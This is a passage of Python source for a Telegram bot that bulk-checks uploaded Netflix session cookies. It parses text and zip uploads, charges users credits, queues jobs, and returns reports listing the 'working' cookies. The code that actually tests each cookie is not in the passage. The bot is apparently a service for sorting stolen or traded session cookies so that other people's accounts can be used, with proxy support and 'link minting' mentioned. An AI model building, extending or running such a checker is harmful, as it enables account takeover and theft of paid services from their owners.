                ),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception:
            pass


def _progress_text(done, total, valid, expired, errors, skipped, seconds, cancelled=False, thread_error=None, final=False, job_id=None, source=None):
    text = premium_progress(
        done, total, valid, expired, errors, seconds, cancelled=cancelled, final=final
    )
    extra = []
    if job_id:
        extra.append("🆔 Job · " + h_code(str(job_id)))
    if source:
        extra.append("📥 File · " + h_code(str(source)[:40]))
    if skipped:
        extra.append("⏭️ Skipped · " + h_code(str(skipped)))
    if extra:
        text += "\n" + "\n".join(extra)
    if thread_error:
        text += "\n\n⚠️ " + h_code(str(thread_error)[:300])
    return text


def _send_bulk_report(bot, chat_id, blocks, working, expired, errors, skipped, taken, cancelled, last_done, total, source="batch", job_id=None):
    """Always send partial/full working-cookie report when there is anything to ship."""
    if not blocks:
        if cancelled:
            try:
                pct = int(100.0 * last_done / max(total, 1))
                tg_send(
                    bot,
                    chat_id,
                    premium_warn(
                        "Bulk cancelled — no working cookies yet",
                        [
                            "Job · " + h_code(str(job_id or "—")),
                            "Progress · " + h_code("{}/{} ({}%)".format(last_done, total, pct)),
                            "Expired · " + h_code(str(expired)),
                            "Error · " + h_code(str(errors)),
                            "Time · " + h_code("{:.2f}s".format(taken)),
                        ],
                    ),
                )
            except Exception:
                pass
        return

    pct = int(100.0 * last_done / max(total, 1))
    header = (
        "Netflix Bulk Report{}\n"
        "Checked by @netflix_checker_token_bot\n"
        "Working: {} | Expired: {} | Error: {} | Skipped: {}\n"
        "Progress: {}/{} ({}%){}\n"
        "Time Taken: {:.2f}s\n"
        "Source: {}\n"
        "Generated: {}\n\n"
    ).format(
        " (PARTIAL — cancelled)" if cancelled else "",
        working,
        expired,
        errors,
        skipped,
        last_done,
        total,
        pct,
        " — stopped early" if cancelled else "",
        taken,
        source or "batch",
        datetime.now(timezone.utc).isoformat(),
    )
    body = header + "\n".join(blocks)
    body = body.encode("utf-8", errors="surrogatepass").decode("utf-8", errors="replace")
    bio = io.BytesIO(body.encode("utf-8", errors="replace"))
    if cancelled:
        bio.name = "netflix_bulk_partial_{}pct.txt".format(pct)
        caption = "Partial report · {}% · working: {} · cancelled · {:.2f}s".format(
            pct, working, taken
        )
    else:
        bio.name = "netflix_bulk_report.txt"
        caption = "Bulk done · working only: {} · {:.2f}s".format(working, taken)
    try:
        try:
            bio.seek(0)
        except Exception:
            pass
        tg_send_document(bot, chat_id, bio, caption=caption)
    except Exception as exc:
        print("[!] bulk file send: {}".format(exc))
        try:
            tg_send(
                bot,
                chat_id,
                premium_err("Report send failed", [h_code(str(exc)[:200])]),
            )
        except Exception:
            pass


def run_bulk_job(bot, chat_id, bundles, user_id, source="batch", job_id=None, username=""):
    """One bulk job. Multiple jobs can run in parallel (different users or same user multi-file)."""
    if not job_id:
        job_id = _next_job_id()
    total = len(bundles)
    working = 0
    expired = 0
    errors = 0
    skipped = 0
    blocks = []
    progress_id = None
    cancelled = False
    thread_error = None
    t0 = time.time()
    source = (source or "batch")[:80]
    username = (username or "").strip().lstrip("@")

    with BULK_LOCK:
        BULK_JOBS[job_id] = {
            "job_id": job_id,
            "user_id": user_id,
            "username": username,
            "chat_id": chat_id,
            "bot": bot,
            "total": total,
            "done": 0,
            "working": 0,
            "expired": 0,
            "errors": 0,
            "skipped": 0,
            "start": t0,
            "cancel": False,
            "source": source,
        }

    def elapsed():
        return time.time() - t0

    def user_cancelled():
        with BULK_LOCK:
            if user_id in BULK_CANCEL_USERS:
                return True
            job = BULK_JOBS.get(job_id) or {}
            return bool(job.get("cancel"))

    try:
        msg = tg_send(
            bot,
            chat_id,
            _progress_text(
                0, total, 0, 0, 0, 0, 0.0,
                job_id=job_id, source=source,
            ),
        )
        progress_id = msg.message_id if msg else None
    except Exception as exc:
        progress_id = None
        print("[!] bulk progress send failed: {}".format(exc))

    last_progress_edit = [0.0]

    def edit_progress(done, final=False):
        if not progress_id:
            return
        now = time.monotonic()
        if not final and (now - last_progress_edit[0]) < 4.0:
            return
        last_progress_edit[0] = now
        text = _progress_text(
            done,
            total,
            working,
            expired,
            errors,
            skipped,
            elapsed(),
            cancelled=cancelled,
            thread_error=thread_error,
            final=final,
            job_id=job_id,
            source=source,
        )
        for attempt in range(4):
            try:
                bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=progress_id,
                    text=text,
                    parse_mode=PARSE_HTML,
                    disable_web_page_preview=True,
                )
                return
            except RetryAfter as exc:
                print("[!] bulk progress edit: Flood control exceeded. Retry in {} seconds".format(
                    getattr(exc, "retry_after", "?")))
                if attempt >= 3:
                    return
                _sleep_retry_after(exc, "bulk_progress")
            except Exception as exc:
                print("[!] bulk progress edit: {}".format(exc))
                return

    last_done = 0
    try:
        for idx, cookies in enumerate(bundles, 1):
            if user_cancelled():
                cancelled = True
                break
            try:
                ok, bal = take_credit(user_id)
            except Exception as exc:
                errors += 1
                thread_error = "credit: {}".format(exc)
                break
            if not ok:
                skipped += total - idx + 1
                try:
                    tg_send(
                        bot,
                        chat_id,
                        premium_warn(
                            "Out of credits",
                            [
                                "Job · " + h_code(str(job_id)),
                                "Stopped at · " + h_code("{}/{}".format(idx - 1, total)),
                                "Balance · " + h_code("0"),
                                "Remaining cookies skipped.",
                            ],
                        ),
                    )
                except Exception:
                    pass
                break
            try:
                result = check_single_cookie(cookies)
                if not result.get("cookies"):
                    result["cookies"] = cookies
                st = result.get("status")
                if st == "working":
                    working += 1
                    blocks.append(format_bulk_block(result, source=source))
                elif st == "expired":
                    expired += 1
                else:
                    errors += 1
            except Exception as exc:
                errors += 1
                thread_error = str(exc)
                print("[!] bulk cookie error: {}".format(exc))
            last_done = idx
            with BULK_LOCK:
                job = BULK_JOBS.get(job_id)
                if job is not None:
                    job["done"] = last_done
                    job["working"] = working
                    job["expired"] = expired
                    job["errors"] = errors
                    job["skipped"] = skipped
            edit_progress(idx)
    except Exception as exc:
        thread_error = str(exc)
        errors += 1
        print("[!] bulk thread error: {}".format(exc))

    taken = elapsed()
    edit_progress(last_done if cancelled else max(last_done, working + expired + errors), final=True)

    # Cancel summary card
    if cancelled:
        try:
            pct = int(100.0 * last_done / max(total, 1))
            tg_send(
                bot,
                chat_id,
                premium_warn(
                    "Bulk cancelled",
                    [
                        "Job · " + h_code(str(job_id)),
                        "Progress · " + h_code("{}/{} ({}%)".format(last_done, total, pct)),
                        "Valid · " + h_code(str(working)),
                        "Expired · " + h_code(str(expired)),
                        "Error · " + h_code(str(errors)),
                        "Time · " + h_code("{:.2f}s".format(taken)),
                        "",
                        h_i("Partial report of working cookies is attached if any were found."),
                    ],
                ),
            )
        except Exception:
            pass

    # ALWAYS ship report of whatever completed (full or partial on cancel)
    _send_bulk_report(
        bot,
        chat_id,
        blocks,
        working,
        expired,
        errors,
        skipped,
        taken,
        cancelled,
        last_done,
        total,
        source=source,
        job_id=job_id,
    )

    if not blocks and not cancelled:
        try:
            tg_send(
                bot,
                chat_id,
                premium_warn(
                    "Bulk finished",
                    [
                        "Job · " + h_code(str(job_id)),
                        "Working cookies · " + h_code("0"),
                        "Time · " + h_code("{:.2f}s".format(taken)),
                    ],
                ),
            )
        except Exception:
            pass

    # cleanup + start next queued job if any
    next_job = None
    try:
        with BULK_LOCK:
            BULK_JOBS.pop(job_id, None)
            # only clear user cancel flag when THIS user has no more running jobs
            still = any(j.get("user_id") == user_id for j in BULK_JOBS.values())
            if not still:
                BULK_CANCEL_USERS.discard(user_id)
            if BULK_QUEUE and len(BULK_JOBS) < MAX_PARALLEL_BULKS:
                next_job = BULK_QUEUE.pop(0)
    except Exception as exc:
        print("[!] bulk cleanup failed: {}".format(exc))
        next_job = None

    try:
        _notify_queue_positions()
    except Exception as exc:
        print("[!] queue notify failed: {}".format(exc))

    if next_job:
        if isinstance(next_job, dict):
            nbot = next_job.get("bot")
            nchat = next_job.get("chat_id")
            nbundles = next_job.get("bundles") or []
            nuid = next_job.get("user_id")
            nmid = next_job.get("queue_msg_id")
            nsource = next_job.get("source") or "batch"
            nuser = next_job.get("username") or ""
        else:
            nbot, nchat, nbundles, nuid = next_job[0], next_job[1], next_job[2], next_job[3]
            nmid = next_job[4] if len(next_job) >= 5 else None
            nsource = next_job[5] if len(next_job) >= 6 else "batch"
            nuser = ""
        njob = _next_job_id()
        started_note = premium_info(
            "Queued bulk starting",
            [
                "Job · " + h_code(njob),
                "User · " + h_code(_uname(nuser, nuid)),
                "Cookies · " + h_code(str(len(nbundles))),
                "File · " + h_code(str(nsource)[:40]),
            ],
        )
        if nmid:
            try:
                nbot.edit_message_text(
                    chat_id=nchat,
                    message_id=nmid,
                    text=started_note,
                    parse_mode=PARSE_HTML,
                    disable_web_page_preview=True,
                )
            except Exception:
                try:
                    tg_send(nbot, nchat, started_note)
                except Exception:
                    pass
        else:
            try:
                tg_send(nbot, nchat, started_note)
            except Exception:
                pass
        t = threading.Thread(
            target=run_bulk_job,
            args=(nbot, nchat, nbundles, nuid),
            kwargs={"source": nsource, "job_id": njob, "username": nuser},
        )
        t.daemon = True
        t.start()


def enqueue_bulk(bot, chat_id, bundles, user_id, source="batch", username=""):
    """Start bulk immediately if under parallel cap; otherwise queue."""
    need = len(bundles or [])
    source = (source or "batch")[:80]
    if need <= 0:
        try:
            tg_send(bot, chat_id, premium_err("No cookies", ["Nothing to check in that payload."]))
        except Exception:
            pass
        return
    if not is_admin(user_id):
        bal = get_credits(user_id)
        if bal < need:
            try:
                tg_send(
                    bot,
                    chat_id,
                    premium_err(
                        "Not enough credits for bulk",
                        [
                            "Cookies · " + h_code(str(need)),
                            "Need · " + h_code(str(need)),
                            "Balance · " + h_code(str(bal)),
                            "Ask admin · " + h_code("/grant"),
                        ],
                    ),
                )
            except Exception:
                pass
            return

    job_id = _next_job_id()
    username = (username or "").strip().lstrip("@")
    start_now = False
    with BULK_LOCK:
        running = len(BULK_JOBS)
        qlen_now = len(BULK_QUEUE)
        if running >= MAX_PARALLEL_BULKS:
            item = _queue_item(bot, chat_id, bundles, user_id, username, source)
            BULK_QUEUE.append(item)
            pos = len(BULK_QUEUE)
            try:
                m = tg_send(
                    bot,
                    chat_id,
                    premium_info(
                        "Bulk queued",
                        [
                            "Queue id · " + h_code(str(item.get("queue_id"))),
                            "Position · " + h_code(str(pos)),
                            "Cookies · " + h_code(str(need)),
                            "File · " + h_code(source),
                            "User · " + h_code(_uname(username, user_id)),
                            "Running now · " + h_code(str(running)) + " · already queued · " + h_code(str(pos - 1)),
                            "Cancel this · " + h_code("/cancelq " + str(item.get("queue_id"))),
                            "Cancel all yours · " + h_code("/cancel"),
                        ],
                    ),
                )
                item["queue_msg_id"] = m.message_id if m else None
            except Exception:
                pass
            print("[*] bulk queued id={} pos={} user={} queue_len={}".format(
                item.get("queue_id"), pos, user_id, pos))
            return
        start_now = True

    if start_now:
        try:
            tg_send(
                bot,
                chat_id,
                premium_info(
                    "Bulk started",
                    [
                        "Job · " + h_code(job_id),
                        "User · " + h_code(_uname(username, user_id)),
                        "Cookies · " + h_code(str(need)),
                        "File · " + h_code(source),
                        "Send more files anytime — they queue and run one after another.",
                        "Cancel · " + h_code("/cancel") + " stops your job + sends a partial report of what finished.",
                    ],
                ),
            )
        except Exception:
            pass
        t = threading.Thread(
            target=run_bulk_job,
            args=(bot, chat_id, bundles, user_id),
            kwargs={"source": source, "job_id": job_id, "username": username},
        )
        t.daemon = True
        t.start()


def _item_user_id(item):
    if isinstance(item, dict):
        return item.get("user_id")
    if isinstance(item, (list, tuple)) and len(item) >= 4:
        return item[3]
    return None


def _item_bot_chat_mid(item):
    if isinstance(item, dict):
        return item.get("bot"), item.get("chat_id"), item.get("queue_msg_id")
    if isinstance(item, (list, tuple)):
        bot = item[0] if len(item) > 0 else None
        chat = item[1] if len(item) > 1 else None
        mid = item[4] if len(item) > 4 else None
        return bot, chat, mid
    return None, None, None


def cmd_cancel(update, context):
    """Cancel ALL running + queued bulks for this user. Each running job ships partial report."""
    uid = update.effective_user.id
    mine_queue = []
    running_count = 0
    with BULK_LOCK:
        for job in BULK_JOBS.values():
            if job.get("user_id") == uid:
                job["cancel"] = True
                running_count += 1
        if running_count:
            BULK_CANCEL_USERS.add(uid)
        mine_queue = [item for item in BULK_QUEUE if _item_user_id(item) == uid]
        if mine_queue:
            BULK_QUEUE[:] = [item for item in BULK_QUEUE if _item_user_id(item) != uid]

    if not running_count and not mine_queue:
        tg_reply(
            update,
            premium_info("Nothing to cancel", ["No bulk running or queued for you."]),
        )
        return

    for item in mine_queue:
        qbot, qchat, qmid = _item_bot_chat_mid(item)
        if not qbot or not qmid:
            continue
        try:
            qbot.edit_message_text(
                chat_id=qchat,
                message_id=qmid,
                text=premium_warn("Queued bulk cancelled", ["Removed from queue."]),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception:
            pass
    try:
        _notify_queue_positions()
    except Exception:
        pass

    body = []
    if running_count:
        body.append("Stopping " + h_code(str(running_count)) + " running job(s) after current cookie.")
        body.append("Each job will send a " + h_bold("partial report") + " of whatever finished (e.g. 33%, 50%).")
    if mine_queue:
        body.append("Removed " + h_code(str(len(mine_queue))) + " queued job(s).")
    tg_reply(update, premium_ok("Cancel received", body))


def cmd_cancel_all(update, context):
    """Admin: cancel every running + queued bulk for every user."""
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
        return
    running_count = 0
    removed_q = 0
    notify = []  # (bot, chat_id)
    with BULK_LOCK:
        for job in list(BULK_JOBS.values()):
            job["cancel"] = True
            running_count += 1
            BULK_CANCEL_USERS.add(job.get("user_id"))
            if job.get("bot") and job.get("chat_id"):
                notify.append((job.get("bot"), job.get("chat_id")))
        removed_q = len(BULK_QUEUE)
        for item in list(BULK_QUEUE):
            qbot, qchat, qmid = _item_bot_chat_mid(item)
            if qbot and qchat:
                notify.append((qbot, qchat))
            if qbot and qmid:
                try:
                    qbot.edit_message_text(
                        chat_id=qchat,
                        message_id=qmid,
                        text=premium_warn("Queued bulk cancelled by admin", ["All queues cleared."]),
                        parse_mode=PARSE_HTML,
                        disable_web_page_preview=True,
                    )
                except Exception:
                    pass
        BULK_QUEUE[:] = []

    seen = set()
    for bot, chat in notify:
        key = (id(bot), chat)
        if key in seen:
            continue
        seen.add(key)
        try:
            tg_send(
                bot,
                chat,
                premium_warn(
                    "Bulk cancelled by admin",
                    ["All running/queued bulks were stopped.", "Partial reports still ship for running jobs."],
                ),
            )
        except Exception:
            pass

    tg_reply(
        update,
        premium_ok(
            "Cancel all bulk",
            [
                "Running marked stop · " + h_code(str(running_count)),
                "Queue cleared · " + h_code(str(removed_q)),
            ],
        ),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def cmd_cancel_queue(update, context):
    """Cancel one queued job by queue_id (user owns it, or admin any)."""
    uid = update.effective_user.id
    args = context.args if context.args else []
    if not args:
        tg_reply(
            update,
            premium_info(
                "Cancel one queue",
                [
                    h_code("/cancelq <queue_id>"),
                    "Example · " + h_code("/cancelq Q3"),
                    "See id on the queued message or Live Bulks board.",
                ],
            ),
        )
        return
    qid = str(args[0]).strip().upper()
    if not qid.startswith("Q"):
        qid = "Q" + qid
    removed = None
    with BULK_LOCK:
        kept = []
        for item in BULK_QUEUE:
            item_qid = None
            if isinstance(item, dict):
                item_qid = str(item.get("queue_id") or "").upper()
            if item_qid == qid:
                owner = _item_user_id(item)
                if owner == uid or is_admin(uid):
                    removed = item
                    continue
            kept.append(item)
        BULK_QUEUE[:] = kept

    if not removed:
        tg_reply(
            update,
            premium_err(
                "Queue not found",
                [
                    "queue_id · " + h_code(qid),
                    "Not in queue, or not yours.",
                ],
            ),
        )
        return

    qbot, qchat, qmid = _item_bot_chat_mid(removed)
    if qbot and qmid:
        try:
            qbot.edit_message_text(
                chat_id=qchat,
                message_id=qmid,
                text=premium_warn("Queued bulk cancelled", ["queue_id · " + h_code(qid)]),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception:
            pass
    try:
        _notify_queue_positions()
    except Exception:
        pass
    tg_reply(
        update,
        premium_ok(
            "Queue cancelled",
            [
                "queue_id · " + h_code(qid),
                "User · " + h_code(_uname(removed.get("username") if isinstance(removed, dict) else "", _item_user_id(removed))),
                "File · " + h_code(str((removed.get("source") if isinstance(removed, dict) else "") or "")[:40]),
            ],
        ),
    )


def _fmt_elapsed(seconds):
    try:
        s = int(max(0, seconds))
    except Exception:
        s = 0
    h = s // 3600
    m = (s % 3600) // 60
    sec = s % 60
    if h:
        return "{}h {:02d}m {:02d}s".format(h, m, sec)
    if m:
        return "{}m {:02d}s".format(m, sec)
    return "{}s".format(sec)


def cmd_live_bulks(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This board is restricted."]))
        return
    now = time.time()
    body = []
    with BULK_LOCK:
        jobs = list(BULK_JOBS.values())
        queue_snap = list(BULK_QUEUE)
        cancelling = set(BULK_CANCEL_USERS)
        qlen = len(BULK_QUEUE)
        running_n = len(BULK_JOBS)
    body.append(
        h_bold("SUMMARY")
        + " · running "
        + h_code(str(running_n))
        + "/"
        + h_code(str(MAX_PARALLEL_BULKS))
        + " · queue "
        + h_code(str(qlen))
    )
    body.append("")
    if jobs:
        body.append(h_bold("RUNNING") + " · " + h_code(str(len(jobs))) + " / " + h_code(str(MAX_PARALLEL_BULKS)))
        for job in jobs:
            uid = job.get("user_id")
            uname = _uname(job.get("username"), uid)
            flag = " · cancel pending" if uid in cancelling or job.get("cancel") else ""
            elapsed = _fmt_elapsed(now - job.get("start", now))
            body.append(
                "· {} · {} · id {} · {}/{} · {}{}".format(
                    h_code(str(job.get("job_id"))),
                    h_code(uname),
                    h_code(str(uid)),
                    h_code(str(job.get("done", 0))),
                    h_code(str(job.get("total", 0))),
                    h_code(elapsed),
                    flag,
                )
            )
            src = job.get("source") or ""
            if src:
                body.append("  file " + h_code(str(src)[:36]))
        body.append("")
    else:
        body.append(h_bold("RUNNING") + " · none")
        body.append("")
    # Always print queue length even when empty so board never lies
    body.append(h_bold("QUEUE") + " · " + h_code(str(qlen)))
    if queue_snap:
        for i, item in enumerate(queue_snap, 1):
            if isinstance(item, dict):
                quid = item.get("user_id")
                uname = _uname(item.get("username"), quid)
                qn = len(item.get("bundles") or [])
                qsrc = item.get("source") or ""
                qid = item.get("queue_id") or "?"
                qchat = item.get("chat_id")
            else:
                qchat = item[1] if len(item) > 1 else "?"
                quid = item[3] if len(item) > 3 else "?"
                qn = len(item[2]) if len(item) > 2 and item[2] is not None else "?"
                qsrc = item[5] if len(item) > 5 else ""
                qid = "?"
                uname = str(quid)
            body.append(
                "#{}. {} · {} · id {} · cookies {} · chat {} · file {}".format(
                    i,
                    h_code(str(qid)),
                    h_code(uname),
                    h_code(str(quid)),
                    h_code(str(qn)),
                    h_code(str(qchat)),
                    h_code(str(qsrc)[:24]),
                )
            )
            body.append("  cancel · " + h_code("/cancelq " + str(qid)))
        body.append("")
    else:
        body.append(h_i("empty"))
        body.append("")
    body.append("Cancel all · " + h_code("/cancelall"))
    body.append("Force user · " + h_code("/forcecancel <user_id>"))
    body.append(h_i("Buttons below cancel all or one queue id."))

    # Inline: Cancel ALL + one button per queued item
    rows = [[InlineKeyboardButton("🛑 Cancel ALL bulk", callback_data="bulk:cancelall")]]
    for item in queue_snap:
        if not isinstance(item, dict):
            continue
        qid = str(item.get("queue_id") or "")
        if not qid:
            continue
        label = "❌ Cancel {} · {}".format(qid, _uname(item.get("username"), item.get("user_id")))
        if len(label) > 60:
            label = label[:57] + "..."
        rows.append([InlineKeyboardButton(label, callback_data="bulk:cancelq:" + qid)])
    rows.append([InlineKeyboardButton("🔄 Refresh board", callback_data="bulk:refresh")])
    markup = InlineKeyboardMarkup(rows)

    tg_reply(
        update,
        premium_info("Live bulk board", body),
        reply_markup=markup,
    )


def cmd_forcecancel(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This command is restricted."]))
        return
    args = context.args if context.args else []
    if not args:
        tg_reply(
            update,
            premium_info(
                "Force cancel",
                [h_code("/forcecancel <user_id>"), "Use Live Bulks to find ids."],
            ),
        )
        return
    try:
        target = int(args[0])
    except Exception:
        tg_reply(update, premium_err("Invalid input", ["user_id must be a number."]))
        return

    notify_bot = None
    notify_chat = None
    running_count = 0
    removed_q = 0

    with BULK_LOCK:
        for job in BULK_JOBS.values():
            if job.get("user_id") == target:
                job["cancel"] = True
                running_count += 1
                if notify_bot is None:
                    notify_bot = job.get("bot")
                    notify_chat = job.get("chat_id")
        if running_count:
            BULK_CANCEL_USERS.add(target)
        kept = []
        for item in BULK_QUEUE:
            if _item_user_id(item) == target:
                removed_q += 1
                qbot, qchat, qmid = _item_bot_chat_mid(item)
                if notify_bot is None and qbot is not None:
                    notify_bot = qbot
                    notify_chat = qchat
                if qbot and qmid:
                    try:
                        qbot.edit_message_text(
                            chat_id=qchat,
                            message_id=qmid,
                            text=premium_warn(
                                "Queued bulk cancelled by admin",
                                ["Your place in queue was removed."],
                            ),
                            parse_mode=PARSE_HTML,
                            disable_web_page_preview=True,
                        )
                    except Exception:
                        pass
            else:
                kept.append(item)
        BULK_QUEUE[:] = kept

    if not running_count and removed_q == 0:
        tg_reply(
            update,
            premium_info(
                "No bulk found",
                ["user_id · " + h_code(str(target)), "Nothing running or queued."],
            ),
        )
        return

    if notify_bot is not None and notify_chat is not None:
        try:
            if running_count:
                msg = premium_warn(
                    "Bulk cancelled by admin",
                    [
                        "Stopping " + h_code(str(running_count)) + " job(s).",
                        "Partial reports of completed cookies will still be sent.",
                    ],
                )
            else:
                msg = premium_warn(
                    "Bulk cancelled by admin",
                    ["Your queued job was removed."],
                )
            tg_send(notify_bot, notify_chat, msg)
        except Exception:
            pass

    try:
        _notify_queue_positions()
    except Exception:
        pass

    body = ["user_id · " + h_code(str(target))]
    if running_count:
        body.append("Marked " + h_code(str(running_count)) + " running job(s) stop.")
    if removed_q:
        body.append("Removed " + h_code(str(removed_q)) + " queued job(s).")
    body.append("User notified.")
    tg_reply(
        update,
        premium_ok("Force cancel", body),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def extract_bundles_from_payload(data, filename=""):
    """Return list of cookie bundles from raw upload (zip or text)."""
    name = (filename or "").lower()
    raw = data
    if isinstance(raw, bytearray):
        raw = bytes(raw)

    bundles = []

    # ZIP support
    is_zip = name.endswith(".zip")
    if not is_zip and isinstance(raw, (bytes, bytearray)):
        is_zip = raw[:2] == b"PK"

    if is_zip:
        try:
            with zipfile.ZipFile(io.BytesIO(raw)) as zf:
                members = [i for i in zf.infolist() if not i.is_dir()]
                # prefer .txt first
                def sort_key(info):
                    base = info.filename.lower()
                    if base.endswith(".txt"):
                        return 0
                    if base.endswith(".netscape") or base.endswith(".cookies"):
                        return 1
                    return 2
                members.sort(key=sort_key)
                for info in members:
                    base = info.filename.split("/")[-1]
                    if base.startswith(".") or "__MACOSX" in info.filename:
                        continue
                    try:
                        content = zf.read(info)
                    except Exception:
                        continue
                    if not content or content[:2] == b"PK":
                        continue
                    try:
                        text_content = content.decode("utf-8", errors="ignore")
                    except Exception:
                        continue
                    # must look like cookies
                    if "NetflixId" not in text_content and "netflix" not in text_content.lower():
                        continue
                    if not text_content.strip():
                        continue
                    file_bundles = split_cookie_bundles(text_content)
                    if file_bundles:
                        bundles.extend(file_bundles)
                    else:
                        one = load_cookies(text_content)
                        if one:
                            bundles.append(one)
        except Exception as exc:
            raise ValueError("zip read failed: {}".format(exc))
        return bundles

    # plain text / bytes
    if isinstance(raw, (bytes, bytearray)):
        text_content = raw.decode("utf-8", errors="ignore")
    else:
        text_content = str(raw)
    return split_cookie_bundles(text_content)


def handle_document(update, context):
    doc = update.message.document
    if not doc:
        return

    try:
        file = context.bot.get_file(doc.file_id)
        data = file.download_as_bytearray()
    except Exception as e:
        tg_reply(update, premium_err("Download failed", [h_code(str(e)[:200])]))
        return

    uid = update.effective_user.id
    mode = get_mode(uid)
    filename = doc.file_name or ""

    if mode not in ("chk", "bulk"):
        tg_reply(
            update,
            premium_info(
                "Mode required",
                ["Tap Single Check or Bulk Check first, then send the file."],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return

    try:
        bundles = extract_bundles_from_payload(data, filename)
    except Exception as e:
        tg_reply(update, premium_err("Could not read file", [h_code(str(e)[:200])]))
        return

    if not bundles:
        tg_reply(update, premium_err("Parse failed", ["No cookies found in that file."]))
        return

    if mode == "bulk":
        # stay in bulk mode so user can send multiple files back-to-back;
        # first runs now, further files queue
        src_name = filename or "upload"
        enqueue_bulk(
            context.bot,
            update.effective_chat.id,
            bundles,
            update.effective_user.id,
            source=src_name,
            username=(update.effective_user.username or ""),
        )
        return

    USER_MODE[uid] = None
    ok, bal = take_credit(uid)
    if not ok:
        tg_reply(
            update,
            premium_err(
                "Not enough credits",
                [
                    "Need · " + h_code("1"),
                    "Balance · " + h_code(str(bal)),
                    "Ask admin · " + h_code("/grant"),
                ],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return
    status_msg = tg_reply(
        update,
        premium_info(
            "Checking cookie",
            [
                "Status · " + h_bold("LIVE"),
                "Credits left · " + h_code("∞" if is_admin(uid) else str(bal)),
            ],
            footer="Hold on — validating + minting links…",
        ),
    )
    result = check_single_cookie(bundles[0])
    reply_result(status_msg, result, update, context)
    if len(bundles) > 1:
        tg_reply(
            update,
            premium_info(
                "Note",
                [
                    "File had " + h_code(str(len(bundles))) + " cookies.",
                    "Single Check used the first.",
                    "Use Bulk Check for all.",
                ],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )


def handle_text(update, context):
    text_data = (update.message.text or "").strip()
    uid = update.effective_user.id
    low = text_data.lower()

    norm = re.sub(r"^[^a-zA-Z/]+", "", low).strip()

    if norm in ("single check", "/chk", "chk") or low.endswith("single check"):
        return cmd_chk(update, context)
    if norm in ("bulk check", "/bulk", "bulk") or low.endswith("bulk check"):
        return cmd_bulk(update, context)
    if norm in ("cancel bulk", "/cancel", "cancel") or low.endswith("cancel bulk"):
        return cmd_cancel(update, context)
    if norm in ("cancel all bulk", "cancelall", "/cancelall") or low.endswith("cancel all bulk"):
        return cmd_cancel_all(update, context)
    if norm.startswith("cancelq") or norm.startswith("/cancelq") or low.startswith("/cancelq"):
        # parse "/cancelq Q3" from free text
        parts = text_data.split()
        if len(parts) >= 2 and context is not None:
            context.args = [parts[1]]
        return cmd_cancel_queue(update, context)
    if norm in ("status", "/status") or low.endswith("status"):
        return status(update, context)
    if norm in ("my credits", "credits", "/credits") or low.endswith("my credits"):
        return cmd_credits(update, context)
    if norm in ("grant",) or low.endswith("grant"):
        if not is_admin(uid):
            tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
            return
        tg_reply(
            update,
            premium_info(
                "Grant credits",
                [h_code("/grant <user_id> <amount>"), "Example · " + h_code("/grant 123456789 50")],
            ),
        )
        return
    if norm in ("set credits", "setcredits") or low.endswith("set credits"):
        if not is_admin(uid):
            tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
            return
        tg_reply(
            update,
            premium_info(
                "Set credits",
                [
                    h_code("/setcredits <user_id> <amount>"),
                    "Example · " + h_code("/setcredits 123456789 100"),
                ],
            ),
        )
        return
    if norm in ("user credits",) or low.endswith("user credits"):
        if not is_admin(uid):
            tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
            return
        tg_reply(
            update,
            premium_info(
                "User credits",
                [h_code("/credits <user_id>"), "Example · " + h_code("/credits 123456789")],
            ),
        )
        return
    if norm in ("live bulks", "livebulks", "/bulks", "bulks") or low.endswith("live bulks"):
        return cmd_live_bulks(update, context)
    if norm in ("forcecancel", "/forcecancel") or low.startswith("/forcecancel"):
        return cmd_forcecancel(update, context)
    if norm in ("help", "/help", "/start", "start") or low.endswith("help") or low.endswith("start"):
        return start(update, context)

    mode = get_mode(uid)
    if mode not in ("chk", "bulk"):
        tg_reply(
            update,
            premium_info(
                "Mode required",
                ["Tap Single Check or Bulk Check first, then send cookies."],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return

    if mode == "bulk":
        bundles = split_cookie_bundles(text_data)
        if not bundles:
            tg_reply(update, premium_err("Parse failed", ["Could not parse cookies from text."]))
            return
        # stay in bulk mode for more pastes/files
        enqueue_bulk(
            context.bot,
            update.effective_chat.id,
            bundles,
            update.effective_user.id,
            source="paste",
            username=(update.effective_user.username or ""),
        )
        return

    USER_MODE[uid] = None
    run_single(update, context, text_data)



def on_bulk_callback(update, context):
    """Inline buttons from Live bulk board."""
    query = update.callback_query
    if not query:
        return
    try:
        query.answer()
    except Exception:
        pass
    uid = query.from_user.id if query.from_user else None
    if not uid or not is_admin(uid):
        try:
            query.edit_message_text(
                text=premium_err("Admin only", ["This board is restricted."]),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception:
            pass
        return
    data = (query.data or "").strip()
    # Fake an update-like object for command reuse is messy; call logic directly
    class _U(object):
        pass
    fake = _U()
    fake.effective_user = query.from_user
    fake.effective_chat = query.message.chat if query.message else None
    fake.message = query.message

    if data == "bulk:cancelall":
        cmd_cancel_all(fake, context)
        try:
            cmd_live_bulks(fake, context)
        except Exception:
            pass
        return
    if data == "bulk:refresh":
        try:
            cmd_live_bulks(fake, context)
        except Exception:
            pass
        return
    if data.startswith("bulk:cancelq:"):
        qid = data.split(":", 2)[-1]
        context.args = [qid]
        cmd_cancel_queue(fake, context)
        try:
            cmd_live_bulks(fake, context)
        except Exception:
            pass
        return


def main():
    global VALID_PROXIES
    VALID_PROXIES = []
    # optional proxy file
    proxy_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "proxies.txt")
    if os.path.isfile(proxy_path):
        with open(proxy_path, "r") as fh:
